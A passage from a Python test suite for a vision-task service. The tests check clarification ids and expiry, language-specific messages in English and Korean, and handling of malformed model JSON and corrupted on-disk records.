        other, st, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_bad_or_stale_choices_are_refused_by_code.2"], [], clarification_id=cid, option_id=oid)
        self.assertEqual((other["error"], st), ("clarification_mismatch", 409))
        rec_path = self.svc.store.root / "clarifications" / f"{cid}.json"
        rec = json.loads(rec_path.read_text(encoding="utf-8"))
        rec["expires"] = 1.0
        rec_path.write_text(json.dumps(rec), encoding="utf-8")
        old, st, _ = self.ask("ko", text, [], clarification_id=cid, option_id=oid)
        self.assertEqual((old["error"], st, rec_path.exists()), ("clarification_expired", 409, False))
        stale = dict(rec, clarification_id="clar_" + "1" * 24, expires=1.0)                          # expired ones are deleted when a record is written
        (rec_path.parent / f"{stale['clarification_id']}.json").write_text(json.dumps(stale), encoding="utf-8")
        self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        self.assertFalse((rec_path.parent / f"{stale['clarification_id']}.json").exists())
        self.assertEqual(old["message"], KO["InterpretationSentencesFollowTheRequestLanguage.test_bad_or_stale_choices_are_refused_by_code.3"])
        for n, bad in (("2", float("nan")), ("4", float("inf"))):                                       # a deadline that is a non-finite number counts as expired
            odd = dict(rec, clarification_id="clar_" + n * 24, expires=bad)
            (rec_path.parent / f"{odd['clarification_id']}.json").write_text(json.dumps(odd), encoding="utf-8")
            gone, st, _ = self.ask("en", text, [], clarification_id=odd["clarification_id"], option_id=oid)
            self.assertEqual((gone["error"], st), ("clarification_expired", 409), bad)
        (rec_path.parent / ("clar_" + "3" * 24 + ".json")).mkdir()                                     # the new record is written even if one cannot be deleted
        again, _, _ = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        self.assertIn("clarification_id", again["clarification"])

    def test_a_second_round_question_can_be_answered_by_id(self):
        ask1 = self.J({"kind": "clarify", "question": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.1"], "options": [KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.2"], KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.3"]]})
        ask2 = self.J({"kind": "clarify", "question": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.4"], "options": [KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.5"], KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.6"]]})
        r1, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.7"], [ask1])
        c1 = r1["clarification"]
        self.assertEqual((c1["origin"], c1["reason"], [x["label"] for x in c1["choices"]]), ("model", "ambiguous_request", [KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.8"], KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.9"]]))   # text written by the model stays as is
        other, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.10"], [ask1])                                       # even with the same choice text, a different clarification has different ids
        self.assertNotEqual(other["clarification"]["choices"][0]["option_id"], c1["choices"][0]["option_id"])
        loose, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.11"], [self.J({"kind": "clarify", "question": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.12"], "options": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.13"]})])
        self.assertEqual((loose["clarification"]["options"], len(loose["clarification"]["choices"])), ([KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.14"]], 1))   # choices that came as a single string (the old version split it per character)
        r2, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.15"], [ask2], clarification_id=c1["clarification_id"], option_id=c1["choices"][0]["option_id"])
        c2 = r2["clarification"]
        self.assertNotEqual(c2["clarification_id"], c1["clarification_id"])                              # a different earlier answer means a different clarification
        people = {"action": "count", "roles": [{"role_id": "person", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.16"]}], "conditions": [],
                  "aggregate": {"kind": "count", "of": "person", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "person"}}
        r3, st, calls = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.17"], [self.J({"kind": "task", "task": people})], clarification_id=c2["clarification_id"],
                                 option_id=c2["choices"][1]["option_id"])
        self.assertEqual((st, r3["task"]["request"]), (201, KO["InterpretationSentencesFollowTheRequestLanguage.test_a_second_round_question_can_be_answered_by_id.18"]))           # attached to the original request (earlier answers are dropped, as on the old path)

    def test_repairs_failures_and_spec_checks_follow_the_request_language(self):
        gender = {"action": "count", "roles": [{"role_id": "person", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.1"]}], "conditions": [],
                  "aggregate": {"kind": "count", "of": "person", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "person"}}
        en, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.2"], [self.J({"kind": "task", "task": gender, "summary": "s", "assumptions": []})])
        ko, _, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.3"], [self.J({"kind": "task", "task": gender, "summary": "s", "assumptions": []})])
        self.assertEqual(en["interpretation"]["repairs"], [KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.4"]])
        self.assertEqual(ko["interpretation"]["repairs"], [KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.5"]])
        bad, st, calls = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.6"], ["not json", "[1, 2]"])
        self.assertEqual((bad["error"], st, bad["details"]["errors"]), ("interpretation_invalid", 422, [{"kind": "json", "message": "The model did not answer with a single JSON object."}]))
        self.assertIn(KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.7"], calls[1][-1]["content"])                         # the LLM gets the old Korean as is (no hidden fields)
        self.assertNotIn("_user", calls[1][-1]["content"])
        from tasks.service import ServiceError
        task = {"spec_version": "efantas.task/v0", "task_id": "t_bad9", "request": "r", "action": "count", "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                "roles": [{"role_id": "a", "concept": "person"}, {"role_id": "b", "concept": "dog"}], "conditions": [],
                "aggregate": {"kind": "count", "of": "a", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "a"}}
        for lang, want in (("en", "Role 'b' (dog) is neither the target the result returns"), ("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_repairs_failures_and_spec_checks_follow_the_request_language.8"])):
            tok = i18n.use(lang)
            try:
                with self.assertRaises(ServiceError) as cm:
                    self.svc.put_task(task)
                issues = i18n.resolve(cm.exception.details)["issues"]
            finally:
                i18n.reset(tok)
            self.assertEqual((cm.exception.code, issues[0]["code"], issues[0]["message"].startswith(want), "_user" in issues[0]), ("task_semantic_invalid", "unused_role", True, False))

    def test_server_written_unexpressed_parts_follow_the_request_language(self):
        from tasks import planner
        from tasks.service import TaskService
        nested = {"action": "find", "roles": [{"role_id": "store", "concept": "store"}, {"role_id": "sign", "concept": "sign", "parent_role_id": "store"},
                                              {"role_id": "txt", "concept": "text", "parent_role_id": "sign"}],
                  "conditions": [{"condition_id": "t", "role_id": "txt", "kind": "text", "operator": "contains", "value": "OPEN"}],
                  "match": {"semantics": "strict", "expr": {"op": "condition", "condition_id": "t"}}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "sign"}}
        en, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.1"], [self.J({"kind": "task", "task": nested, "summary": "s", "assumptions": []})])
        self.assertEqual(en["interpretation"]["unexpressed"][0], "only the 'sign' attached to 'store'")
        note = self.svc.store.get_task_note(en["task"]["task_id"])
        self.assertEqual((note["unexpressed"][0], sorted(note["unexpressed_msgs"])), (KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.2"], ["0"]))      # the memo holds the source text + a message per spot
        people = {"spec_version": "efantas.task/v0", "task_id": "t_interp9_plan", "request": "r", "action": "count", "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                  "roles": [{"role_id": "person", "concept": "person"}], "conditions": [], "aggregate": {"kind": "count", "of": "person", "scope": "frame"},
                  "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "person"}}
        self.svc.put_task(people)
        with _Device(self.root, ready=True):
            plan = self.svc.make_plan("t_interp9_plan")["plan"]                                       # attaches the missing parts to a real plan that follows the contract
        side = {"messages": {}}
        with_ko = planner.with_unexpressed(plan, note["unexpressed"], side=None)
        out = planner.with_unexpressed(plan, note["unexpressed"], side=side, msgs=note["unexpressed_msgs"])
        self.assertEqual(out["quality"]["scope"], with_ko["quality"]["scope"])                             # the Korean is the same text even with the memo's messages
        shown = i18n.show(out, side=side["messages"], lang="en")["quality"]["scope"]
        self.assertIn(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.3"], shown)
        m = TaskService._result_summary(note["unexpressed"], {"roles": [], "conditions": [], "output": {"role_id": "x"}}, {"items": []}, {"nodes": []}, None, msgs=note["unexpressed_msgs"])
        plain = TaskService._result_summary(note["unexpressed"], {"roles": [], "conditions": [], "output": {"role_id": "x"}}, {"items": []}, {"nodes": []}, None)
        self.assertEqual(i18n.source_text(m), i18n.source_text(plain))
        self.assertIn(KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.4"], m.text("en"))
        self.assertEqual(en["interpretation"]["warnings"][0]["message"],                                  # warnings use the same message too (no Korean part inserted)
                         "The part 'only the 'sign' attached to 'store'' of the request could not be put into the task spec — it is not reflected in the result.")
        ko, _, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.5"], [self.J({"kind": "task", "task": nested, "summary": "s", "assumptions": []})])
        self.assertEqual(ko["interpretation"]["warnings"][0]["message"], KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.6"])
        top = "big " * 47 + "building"                                                                    # finds the message for that spot even when the source part is cut at over 200 characters
        long = {**nested, "roles": [dict(nested["roles"][0], concept=top), *nested["roles"][1:]]}
        en2, _, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.7"], [self.J({"kind": "task", "task": long, "summary": "s", "assumptions": []})])
        ko2, _, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.8"], [self.J({"kind": "task", "task": long, "summary": "s", "assumptions": []})])
        part = en2["interpretation"]["unexpressed"][0]
        self.assertEqual((part.startswith("only the 'sign' attached to 'big big"), len(part)), (True, 200))
        self.assertEqual(ko2["interpretation"]["unexpressed"][0], f"'{top}{KO['InterpretationSentencesFollowTheRequestLanguage.test_server_written_unexpressed_parts_follow_the_request_language.9']}"[:200])
        self.assertEqual(sorted(self.svc.store.get_task_note(en2["task"]["task_id"])["unexpressed_msgs"]), ["0"])

    def test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split(self):
        cases = (([1, "", "  ", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.1"], None, {}], ["1", "", "  ", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.2"], "None", "{}"], ["1", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.3"], "None", "{}"]), ({KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.4"]: 1, KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.5"]: 2}, [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.6"], KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.7"]], [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.8"], KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.9"]]),
                 (KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.10"], [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.11"]], [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.12"]]), ("", [], []), ("  ", [], []), (True, [], []), (3, [], []), (None, [], []))
        for raw, options, labels in cases:
            out, st, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.13"], [self.J({"kind": "clarify", "question": KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.14"], "options": raw})])
            c = out["clarification"]
            self.assertEqual((st, c["options"], [x["label"] for x in c.get("choices", [])]), (200, options, labels), raw)   # the old field keeps the old text as is · ids leave out empty · duplicate ones
        for raw, want in (("", []), ("  ", []), (KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.15"], [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.16"]]), ([1, "a", None], ["1", "a", "None"]), ({"x": 1}, ["x"]), (7, []), (None, [])):
            out, st, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_lists_keep_the_old_text_and_only_a_single_string_stops_being_split.17"], [self.J({"kind": "task", "task": self.MOTO, "summary": "s", "assumptions": raw})])
            self.assertEqual((st, out["interpretation"]["assumptions"]), (201, want), raw)

    def test_a_long_model_option_is_chosen_by_id_like_the_old_reply(self):
        ask = self.J({"kind": "clarify", "question": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.1"], "options": [KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.2"] * 604, KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.3"]]})
        c = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.4"], [ask])[0]["clarification"]
        people = {"action": "count", "roles": [{"role_id": "person", "concept": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.5"]}], "conditions": [],
                  "aggregate": {"kind": "count", "of": "person", "scope": "frame"}, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "person"}}
        legacy, s1, calls_legacy = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.6"], [self.J({"kind": "task", "task": people})] * 2, reply=c["options"][0])
        by_id, s2, calls_id = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.7"], [self.J({"kind": "task", "task": people})] * 2,
                                       clarification_id=c["clarification_id"], option_id=c["choices"][0]["option_id"])
        self.assertEqual((s2, calls_id), (s1, calls_legacy))                                               # cut when attaching, as on the old path (not rejected when nothing was added)
        self.assertNotEqual(s2, 400)
        more, s3, calls = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.8"], [], clarification_id=c["clarification_id"], option_id=c["choices"][0]["option_id"], reply=KO["InterpretationSentencesFollowTheRequestLanguage.test_a_long_model_option_is_chosen_by_id_like_the_old_reply.9"])
        self.assertEqual((more.get("error"), s3, calls), ("reply_too_long", 400, []))                       # rejected only when added words would be cut off

    def test_a_label_written_back_in_any_language_is_not_added_text(self):
        from unittest import mock
        text = KO["InterpretationSentencesFollowTheRequestLanguage.test_a_label_written_back_in_any_language_is_not_added_text.1"]
        c = self.ask("ja", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)[0]["clarification"]
        _, _, calls_legacy = self.ask("ja", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, reply=c["options"][0])
        with mock.patch.dict(i18n.catalog("ja")["messages"], {"interpret.choice.proceed_without": "「{word}」なしで続ける"}):   # a language file added after the record was stored
            _, _, calls = self.ask("ja", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, clarification_id=c["clarification_id"],
                                   option_id=c["choices"][0]["option_id"], reply=KO["InterpretationSentencesFollowTheRequestLanguage.test_a_label_written_back_in_any_language_is_not_added_text.2"])
        self.assertEqual(calls, calls_legacy)

    def test_model_json_with_nan_or_infinity_is_asked_again(self):
        for word in ("Infinity", "1e999", "-1E999"):                                                      # overflowing numbers become infinite too
            bad = self.J({"kind": "task", "task": dict(self.MOTO, constraints={"max_external_cost_usd": 1.5})}).replace("1.5", word)
            out, st, calls = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.1"], [bad, self.J({"kind": "task", "task": self.MOTO})])
            self.assertEqual((st, len(calls), "constraints" in out["task"]), (201, 2, False), word)
            self.assertIn(KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.2"], calls[1][-1]["content"])
        lone = self.J({"kind": "task", "task": self.MOTO, "unexpressed": [KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.3"]]}).replace("X", "\\ud800")   # an unpaired surrogate — it used to blow up while writing the memo
        out, st, calls = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.4"], [lone, self.J({"kind": "task", "task": self.MOTO})])
        self.assertEqual((st, len(calls), out["interpretation"].get("unexpressed")), (201, 2, None))
        for kw in ({"text": KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.5"]}, {"text": KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.6"], "reply": "\udc00"}, {"text": KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.7"], "selection": "\ud800"}):
            text = kw.pop("text")
            out, st, calls = self.ask("en", text, [], **kw)                                                   # request text that cannot be recorded: 400 up front
            self.assertEqual((out.get("error"), st, calls), ("bad_request", 400, []), kw)
        from tasks.service import ServiceError
        for bad_input in ("in_\ud800", "\udc00"):                                                         # the input id gets 404 as in the old version (not an id form)
            tok = i18n.use("ko")
            try:
                with self.assertRaises(ServiceError) as cm:
                    self.svc.interpret(KO["InterpretationSentencesFollowTheRequestLanguage.test_model_json_with_nan_or_infinity_is_asked_again.8"], bad_input)
            finally:
                i18n.reset(tok)
            self.assertEqual((cm.exception.code, cm.exception.status), ("input_not_found", 404))

    def test_odd_clarification_records_do_not_break_new_questions(self):
        text = KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.1"]
        first = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)[0]["clarification"]
        cid, oid = first["clarification_id"], first["choices"][0]["option_id"]
        folder = self.svc.store.root / "clarifications"
        rec = json.loads((folder / f"{cid}.json").read_text(encoding="utf-8"))
        for n, raw in (("5", '{"expires": 1' + "0" * 400 + "}"), ("6", '{"expires": -1' + "0" * 400 + "}"), ("7", '{"expires": ' + "[" * 100000 + "]" * 100000 + "}")):
            (folder / f"clar_{n * 24}.json").write_text(raw, encoding="utf-8")                             # an integer too large for a float · JSON nested too deep
        deep, st, _ = self.ask("en", text, [], clarification_id="clar_" + "7" * 24, option_id=oid)
        self.assertEqual((deep["error"], st), ("clarification_not_found", 404))                             # an unreadable record counts as missing
        big, st, _ = self.ask("en", text, [], clarification_id="clar_" + "5" * 24, option_id=oid)
        self.assertEqual((big["error"], st), ("clarification_expired", 409))
        again, st, _ = self.ask("ko", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        self.assertEqual((st, "clarification_id" in again["clarification"]), (200, True))
        self.assertFalse(any((folder / f"clar_{n * 24}.json").exists() for n in "567"))                   # cleaned up
        rec["choices"][0]["echo"] = [{"x": 1}, ["y"], 3] + rec["choices"][0]["echo"]                      # odd label fields in a hand-edited record
        deep = {"id": "interpret.choice.proceed_without", "params": {"word": KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.2"]}}
        for _ in range(300):                                                                                # a label message nested too deep (the file reads, rendering overflows)
            deep = {"id": "interpret.choice.proceed_without", "params": {"word": {"$msg": deep}}}
        rec["choices"][0]["label_msg"] = deep
        (folder / f"{cid}.json").write_text(json.dumps(rec), encoding="utf-8")
        _, _, calls_legacy = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, reply=first["options"][0])
        out, st, calls = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, clarification_id=cid, option_id=oid, reply=KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.3"])
        self.assertEqual((st, calls), (201, calls_legacy))                                                 # even if the label message cannot be rendered, the restatement is recognized from the record's label text
        self.assertEqual(out["interpretation"]["reply"]["label"], first["options"][0])                    # the label to show uses the source-language meaning
        ctx = self.svc._clarify_context(text, self.inp["input_id"], None, None, None)
        self.assertEqual(self.svc._clarification_answer(ctx, None, cid, oid)[1]["label"], first["options"][0])   # the label becomes text here (not rendered again in the response)
        rec["choices"][0]["label_msg"] = {"id": "interpret.choice.proceed_without", "params": {"word": "\ud800"}}   # a label that cannot be recorded — the source-language meaning is used
        (folder / f"{cid}.json").write_text(json.dumps(rec), encoding="utf-8")
        odd, st, _ = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, clarification_id=cid, option_id=oid)
        self.assertEqual((st, odd["interpretation"]["reply"]["label"]), (201, first["options"][0]))
        json.dumps(odd, ensure_ascii=False).encode("utf-8")
        bad = json.loads(json.dumps(rec))
        bad["choices"][0]["reply"] = KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.4"]                                                    # a source-language meaning that cannot be recorded — an unreadable record
        (folder / f"{cid}.json").write_text(json.dumps(bad), encoding="utf-8")
        gone, st, calls = self.ask("en", text, [], clarification_id=cid, option_id=oid)
        self.assertEqual((gone["error"], st, calls), ("clarification_not_found", 404, []))
        tok = i18n.use("en")
        try:
            rec["choices"][0]["label_msg"] = {"id": "interpret.choice.proceed_without", "params": {"word": KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.5"]}}
            (folder / f"{cid}.json").write_text(json.dumps(rec), encoding="utf-8")
            label = self.svc._clarification_answer(ctx, None, cid, oid)[1]["label"]
        finally:
            i18n.reset(tok)
        self.assertEqual(label, KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.6"])                                                # text in the request language
        rec["choices"][0].pop("label_msg")
        (folder / f"{cid}.json").write_text(json.dumps(rec), encoding="utf-8")
        _, st, calls = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2, clarification_id=cid, option_id=oid, reply=KO["InterpretationSentencesFollowTheRequestLanguage.test_odd_clarification_records_do_not_break_new_questions.7"])
        self.assertEqual((st, calls), (201, calls_legacy))                                                 # even with a non-text label field, the source label counts as a restatement
        rec["expires"] = 1.0
        (folder / f"{cid}.json").write_text(json.dumps(rec), encoding="utf-8")
        folder.chmod(0o555)                                                                                 # a folder nothing can be deleted from — expired is still expired (409)
        try:
            gone, st, _ = self.ask("en", text, [], clarification_id=cid, option_id=oid)
        finally:
            folder.chmod(0o755)
        self.assertEqual((gone["error"], st), ("clarification_expired", 409))
        from unittest import mock
        with mock.patch.object(self.svc.store, "put_clarification", side_effect=RuntimeError("store broke")):   # if the record cannot be stored, the question is asked without ids
            plain, st, _ = self.ask("en", text, [self.J({"kind": "task", "task": self.MOTO})] * 2)
        self.assertEqual((st, "clarification_id" in plain["clarification"], plain["clarification"]["options"]), (200, False, first["options"]))

    def test_two_long_server_parts_keep_their_own_sentences(self):
        long = "big " * 50
        two = {"action": "find", "roles": [{"role_id": "store", "concept": long + "store"}, {"role_id": "sign", "concept": "sign", "parent_role_id": "store"},
                                           {"role_id": "t1", "concept": "text", "parent_role_id": "sign"}, {"role_id": "wall", "concept": long + "wall"},
                                           {"role_id": "plate", "concept": "plate", "parent_role_id": "wall"}, {"role_id": "t2", "concept": "text", "parent_role_id": "plate"}],
               "conditions": [{"condition_id": "a", "role_id": "t1", "kind": "text", "operator": "contains", "value": "OPEN"},
                              {"condition_id": "b", "role_id": "t2", "kind": "text", "operator": "contains", "value": "OPEN"}],
               "match": {"semantics": "strict", "expr": {"op": "all", "args": [{"op": "condition", "condition_id": "a"}, {"op": "condition", "condition_id": "b"}]}},
               "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "sign"}}
        ans = self.J({"kind": "task", "task": two, "summary": "s", "assumptions": [], "unexpressed": [KO["InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.1"]]})   # the parts the model stated come first — paired by position
        # the second chain (wall → plate → text) is outside the output's family, so the full path asks back as a request about two targets —
        # the pairing of the two long server parts is checked where it is made (assemble), in both languages
        from tasks import interpret
        answer = json.loads(ans)
        interpret.assemble(answer, "task_long_parts", KO["InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.2"], {"input_id": "in_x", "kind": "image"})
        parts, msgs = interpret.unexpressed_parts(answer), interpret.unexpressed_part_msgs(answer)
        self.assertEqual((parts[0], msgs[0]), (KO["InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.3"], None))                    # the parts the model stated come first
        self.assertEqual(parts[1:3], [f"'{long}{KO['InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.4']}"[:200], f"'{long}{KO['InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.5']}"[:200]])
        self.assertEqual([(m.text("en").startswith(f"only the '{x}' attached to 'big big"), len(m.text("en"))) for m, x in zip(msgs[1:3], ("sign", "plate"))], [(True, 200)] * 2)
        en, st, _ = self.ask("en", KO["InterpretationSentencesFollowTheRequestLanguage.test_two_long_server_parts_keep_their_own_sentences.6"], [ans] * 2)
        self.assertEqual((st, en["task"], en["readiness"]["reasons"][0]["code"]), (200, None, "inexpressible_request"))

    def test_a_single_string_assumption_survives_a_backdrop_request(self):
        out, st, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.1"], [self.J({"kind": "task", "task": self.MOTO, "summary": "s", "assumptions": KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.2"]})])
        self.assertEqual((st, out["interpretation"]["assumptions"][0]), (201, KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.3"]))
        self.assertEqual(len(out["interpretation"]["assumptions"]), 2)                                     # together with the context assumption the server added
        obj, st, _ = self.ask("ko", KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.4"], [self.J({"kind": "task", "task": self.MOTO, "summary": "s", "assumptions": {KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.5"]: 1}})])
        self.assertEqual((st, len(obj["interpretation"]["assumptions"]), KO["InterpretationSentencesFollowTheRequestLanguage.test_a_single_string_assumption_survives_a_backdrop_request.6"] in obj["interpretation"]["assumptions"]), (201, 1, False))   # objects as in the old version (context assumption only)


class JudgmentReasonsFollowTheRequestLanguage(unittest.TestCase):
    """Verdict reasons composed by the worker process (data.items[].reason · condition_results[].reason · identity match) go into the run record (run.json) as source text as is;
    the ids and values go on a separate line after the result line (reason_msgs) → the server checks them and puts them in the run's side file → responses use the request language. Codes · verdicts · counts · evidence are unchanged."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_reasons_"))
        cls.svc = TaskService(root=cls.root, server_instance_id="srv_i18n_runfail")

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    under = staticmethod(StatusSentencesAreResolvedWhereTheyLeave.under)
    record = RunFailuresAreReadInTheRequestLanguage.record
    shown = RunFailuresAreReadInTheRequestLanguage.shown
    FR = {"input_id": "in_i18n", "frame_index": 0, "pts_s": 0.0, "width": 640, "height": 480}
    M = {"card_id": "builtin:test", "revision": "1", "runtime": "cpu"}

    def emitted(self, r) -> list:
        """Collects the worker process's report lines (standard output) as is — JSON lines that went through Runner.run's emit"""
        import io
